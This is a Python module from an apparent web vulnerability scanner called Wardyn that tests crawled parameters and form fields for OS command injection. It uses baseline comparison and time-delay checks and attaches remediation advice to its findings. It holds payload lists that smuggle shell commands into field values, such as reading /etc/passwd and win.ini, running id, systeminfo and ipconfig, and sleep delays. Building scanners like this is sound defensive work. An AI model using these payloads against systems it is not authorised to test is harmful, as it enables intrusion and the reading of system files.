"""
Wardyn - Command Injection Scanner

Detects OS command injection by injecting time-based and output-based
payloads, then checking for indicators in the response.

Detection approach:
- Injects shell metacharacters that trigger identifiable output
- Uses time-based detection (sleep commands) as a secondary check
- Pattern-based: looks for specific response markers
- Tests parameters whose names suggest shell interaction
"""

from __future__ import annotations

import time

import httpx
from loguru import logger

from backend.config import Severity
from backend.models import Vulnerability
from backend.scanner.base import BaseScanner

# Payloads and their expected response markers.
#
# Rules for choosing a marker (see _test_output_based — a marker that is
# present in the BASELINE response is auto-discarded at runtime, so weak
# markers can never produce a finding on their own):
#   * the marker must be produced by command OUTPUT, not by the payload
#     itself (otherwise a merely-reflected parameter would "match").
#   * single-character / ubiquitous markers are forbidden. A bare backslash
#     appears in nearly every HTML/JS payload (escaped quotes, \uXXXX, JS
#     regex, Windows paths) and caused a 100% false-positive rate for
#     "| whoami". whoami output is not distinguishable from page noise, so
#     those payloads were removed entirely rather than kept with a marker
#     that can never be trusted.
OUTPUT_PAYLOADS = [
    # Linux — semicolon separator
    ("; cat /etc/passwd", "root:"),
    ("; cat /etc/passwd #", "root:"),
    # Linux — pipe separator
    ("| cat /etc/passwd", "root:"),
    ("|| cat /etc/passwd", "root:"),
    # Linux — substitution
    ("$(cat /etc/passwd)", "root:"),
    ("`cat /etc/passwd`", "root:"),
    # Linux — AND operator
    ("&& cat /etc/passwd", "root:"),
    # Linux — newline injection
    ("%0a cat /etc/passwd", "root:"),
    ("\ncat /etc/passwd", "root:"),
    # Linux — id / uname
    ("; id", "uid="),
    ("| id", "uid="),
    ("$(id)", "uid="),
    ("`id`", "uid="),
    ("&& id", "uid="),
    ("; uname -a", "Linux"),
    ("| uname -a", "Linux"),
    ("&& uname -a", "Linux"),
    # Windows — various separators
    ("| type C:\\windows\\win.ini", "[fonts]"),
    ("& type C:\\windows\\win.ini", "[fonts]"),
    ("&& type C:\\windows\\win.ini", "[fonts]"),
    ("|| type C:\\windows\\win.ini", "[fonts]"),
    # Windows — additional info commands
    ("& dir C:\\", "Directory of"),
    ("| systeminfo", "OS Name"),
    ("| ipconfig", "IPv4 Address"),
]

# Benign value used to fetch the pre-injection control response.
BASELINE_VALUE = "wardyn_baseline_probe"

# Time-based payloads (sleep N seconds)
TIME_PAYLOADS = [
    "; sleep 5",
    "| sleep 5",
    "$(sleep 5)",
    "`sleep 5`",
    "&& sleep 5",
    "|| sleep 5",
    "%0asleep 5",
    "& ping -c 5 127.0.0.1 &",  # Linux ping delay
    "& ping -n 5 127.0.0.1",  # Windows ping delay
    "; timeout 5",  # Linux timeout
]

# Parameter names that suggest shell interaction
SUSPICIOUS_PARAM_NAMES = {
    "cmd",
    "exec",
    "command",
    "execute",
    "run",
    "ping",
    "query",
    "host",
    "hostname",
    "ip",
    "address",
    "dir",
    "path",
    "file",
    "filename",
    "process",
    "daemon",
    "upload",
    "download",
    "log",
    "email",
    "url",
    "uri",
    "src",
    "dest",
    "redirect",
    "target",
    "shell",
    "script",
    "code",
    "system",
    "tool",
    "input",
    "search",
    "q",
    "name",
    "report",
    "data",
}


class CommandInjectionScanner(BaseScanner):
    name = "cmdi"
    description = "OS Command Injection Scanner (pattern-based)"

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        # url+method → pre-injection control body (or None if unavailable)
        self._baseline_cache: dict[tuple[str, str], str | None] = {}

    def _is_suspicious_param(self, param_name: str) -> bool:
        """Check if a parameter name suggests possible shell interaction."""
        name_lower = param_name.lower().replace("-", "").replace("_", "")
        return any(kw in name_lower for kw in SUSPICIOUS_PARAM_NAMES)

    async def _baseline_text(
        self,
        client: httpx.AsyncClient,
        url: str,
        method: str,
        param: str,
    ) -> str | None:
        """
        Fetch (and cache) the control response for an endpoint.

        A marker is only meaningful if it is ABSENT from this control
        response — otherwise it is just page content and reporting it
        would be a false positive. Returns None when the control request
        fails, which makes the scanner report nothing (fail-closed).
        """
        key = (url, method)
        if key in self._baseline_cache:
            return self._baseline_cache[key]

        try:
            if method == "GET":
                resp = await self._request(
                    client, "GET", url, params={param: BASELINE_VALUE}
                )
            else:
                resp = await self._request(
                    client, "POST", url, data={param: BASELINE_VALUE}
                )
            text = resp.text if resp is not None else None
        except Exception:  # noqa: BLE001
            text = None

        self._baseline_cache[key] = text
        return text

    async def _test_output_based(
        self,
        client: httpx.AsyncClient,
        url: str,
        param: str,
        method: str = "GET",
    ) -> bool:
        """Test for command injection via output in response."""
        baseline = await self._baseline_text(client, url, method, param)
        if baseline is None:
            # No control response → cannot distinguish output from page
            # noise. Reporting here is how false positives are born, so we
            # deliberately report nothing.
            logger.debug(f"[{self.name}] No baseline for {url} — skipping '{param}'")
            return False

        for payload, marker in OUTPUT_PAYLOADS:
            # Marker already present before injection → it is ordinary page
            # content, so its presence after injection proves nothing.
            if marker in baseline:
                continue

            if method == "GET":
                resp = await self._request(client, "GET", url, params={param: payload})
            else:
                resp = await self._request(client, "POST", url, data={param: payload})

            if resp is None:
                continue

            if marker in resp.text:
                self._add_finding(
                    Vulnerability(
                        name=(
                            f"Command Injection via {method} " f"parameter '{param}'"
                        ),
                        category="Command Injection",
                        severity=Severity.CRITICAL,
                        url=url,
                        method=method,
                        parameter=param,
                        payload=payload,
                        evidence=self._snippet(resp.text, 300),
                        description=(
                            f"The parameter '{param}' is vulnerable to OS command "
                            f"injection. The payload '{payload}' caused the server "
                            f"to execute a system command, and the output (marker: "
                            f"'{marker}') appeared in the response. The marker was "
                            f"absent from the pre-injection control response, so "
                            f"it is not page content."
                        ),
                        impact=(
                            "An attacker can execute arbitrary operating system "
                            "commands on the server, leading to complete server "
                            "compromise, data theft, and lateral movement."
                        ),
                        recommendation=(
                            "1. NEVER pass user input to shell commands.\n"
                            "2. Use language-native APIs instead of system/exec calls.\n"
                            "3. If shell interaction is unavoidable, use strict "
                            "allowlists and escape all special characters.\n"
                            "4. Run the application with minimal OS privileges."
                        ),
                        confidence="high",
                        raw_response_snippet=self._snippet(resp.text),
                    )
                )
                return True

        return False

    async def _test_time_based(
        self,
        client: httpx.AsyncClient,
        url: str,
        param: str,
        method: str = "GET",
    ) -> None:
        """Test for blind command injection via response time."""
        # Get baseline response time
        start = time.time()
        if method == "GET":
            await self._request(client, "GET", url, params={param: "harmless"})
        else:
            await self._request(client, "POST", url, data={param: "harmless"})
        baseline_time = time.time() - start

        for payload in TIME_PAYLOADS:
            start = time.time()
            if method == "GET":
                await self._request(client, "GET", url, params={param: payload})
            else:
                await self._request(client, "POST", url, data={param: payload})
            elapsed = time.time() - start

            # If response took significantly longer than baseline
            if elapsed > baseline_time + 4.0:
                # Secondary verification: try a different delay to confirm
                verify_payload = payload.replace("5", "3")
                if verify_payload == payload:
                    verify_payload = (
                        "sleep 3" if "sleep" in payload.lower() else payload
                    )

                start_v = time.time()
                if method == "GET":
                    await self._request(
                        client, "GET", url, params={param: verify_payload}
                    )
                else:
                    await self._request(
                        client, "POST", url, data={param: verify_payload}
                    )
                elapsed_v = time.time() - start_v

                # If second payload also caused delay, high confidence
                delay_confirmed = elapsed_v > baseline_time + 2.0
                total_delay = elapsed - baseline_time

                evidence = (
                    f"Baseline response: {baseline_time:.1f}s, "
                    f"payload response: {elapsed:.1f}s "
                    f"(delay: {total_delay:.1f}s)"
                    + (
                        f". Secondary verification: {elapsed_v:.1f}s "
                        f"(confirms delay pattern)"
                        if delay_confirmed
                        else ""
                    )
                )

                self._add_finding(
                    Vulnerability(
                        name=(
                            f"Blind Command Injection via {method} "
                            f"parameter '{param}'"
                        ),
                        category="Command Injection",
                        severity=Severity.CRITICAL,
                        url=url,
                        method=method,
                        parameter=param,
                        payload=payload,
                        evidence=evidence,
                        description=(
                            f"The parameter '{param}' is vulnerable to blind "
                            f"command injection. A time-delay payload caused the "
                            f"response to take {total_delay:.1f}s longer "
                            f"than the baseline."
                            + (
                                " Secondary verification confirmed the delay "
                                "pattern with a different payload."
                                if delay_confirmed
                                else ""
                            )
                        ),
                        impact=(
                            "Blind command injection allows arbitrary command "
                            "execution even though output is not reflected."
                        ),
                        recommendation=(
                            "Investigate this parameter. Never pass user input "
                            "to shell commands. Use language-native APIs."
                        ),
                        confidence="high",
                    )
                )
                return

    async def scan(self) -> list[Vulnerability]:
        logger.info(
            f"[{self.name}] Starting command injection scan " f"(mode={self.mode})..."
        )
        if self._safe_only:
            logger.info(f"[{self.name}] Safe mode — skipping injection tests")
            return self.findings

        tested: set[str] = set()

        async with self._build_client() as client:
            # Test ALL GET parameters (suspicious ones get both output + time,
            # others get output-based only to save time)
            for endpoint in self.crawl_result.endpoints:
                for param in endpoint.params:
                    key = f"{endpoint.url}|{param}|GET"
                    if key in tested:
                        continue
                    tested.add(key)

                    is_suspicious = self._is_suspicious_param(param)
                    logger.debug(
                        f"[{self.name}] Testing GET param '{param}' on "
                        f"{endpoint.url} (suspicious={is_suspicious})"
                    )

                    found = await self._test_output_based(
                        client, endpoint.url, param, "GET"
                    )
                    # Time-based detection only in attack mode
                    if (
                        not found
                        and is_suspicious
                        and self._mode_allows("time_based_detection")
                    ):
                        await self._test_time_based(client, endpoint.url, param, "GET")

            # Test ALL form fields (output-based for all, time-based for suspicious)
            for form in self.crawl_result.forms:
                for field in form.fields:
                    if field.field_type in ("submit", "button", "file"):
                        continue
                    key = f"{form.action}|{field.name}|{form.method}"
                    if key in tested:
                        continue
                    tested.add(key)

                    is_suspicious = self._is_suspicious_param(field.name)
                    found = await self._test_output_based(
                        client, form.action, field.name, form.method
                    )
                    if (
                        not found
                        and is_suspicious
                        and self._mode_allows("time_based_detection")
                    ):
                        await self._test_time_based(
                            client, form.action, field.name, form.method
                        )

        logger.info(
            f"[{self.name}] Complete — {len(self.findings)} findings, "
            f"{len(tested)} params tested"
        )
        self._log_scan_summary()
        return self.findings
